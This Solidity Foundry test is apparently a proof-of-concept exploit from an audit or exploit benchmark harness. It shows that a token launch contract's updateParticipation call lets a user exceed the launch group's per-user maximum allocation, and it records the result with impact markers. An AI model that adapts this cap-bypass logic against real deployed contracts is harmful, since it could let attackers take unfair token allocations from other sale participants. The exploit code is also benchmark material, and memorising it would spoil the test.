// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Types.sol";

contract Exploit_184_L00_r2 is ExhibitHarness {
    bytes32 private constant NEW_PARTICIPATION_ID = "cm6o2sldi00003b74facm5z9n2";

    function _sign(bytes memory encoded) private view returns (bytes memory) {
        bytes32 structHash = keccak256(encoded);
        bytes32 messageHash = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", structHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(admin.privateKey, messageHash);
        return abi.encodePacked(r, s, v);
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e6, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(testLaunchGroupId, address(currency), cfg, settings);
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _sign(abi.encode(req));
        uint256 amount = _getCurrencyAmount(testLaunchGroupId, address(currency), req.tokenAmount);
        vm.startPrank(user1);
        currency.approve(address(launch), amount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _attack() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: NEW_PARTICIPATION_ID,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 5000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _sign(abi.encode(req));
        uint256 amount = _getCurrencyAmount(testLaunchGroupId, address(currency), req.tokenAmount);
        vm.startPrank(user1);
        currency.approve(address(launch), amount);
        launch.updateParticipation(req, sig);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(user1);

        _createGroup();
        _participate();
        _attack();

        ParticipationInfo memory info = launch.getParticipationInfo(NEW_PARTICIPATION_ID);
        LaunchGroupSettings memory settings = launch.getLaunchGroupSettings(testLaunchGroupId);
        assertTrue(info.tokenAmount > settings.maxTokenAmountPerUser, "max bypass failed");
        _impact("broken_invariant", 1);
        _impact("max_token_amount_exceeded", 1);
    }
}
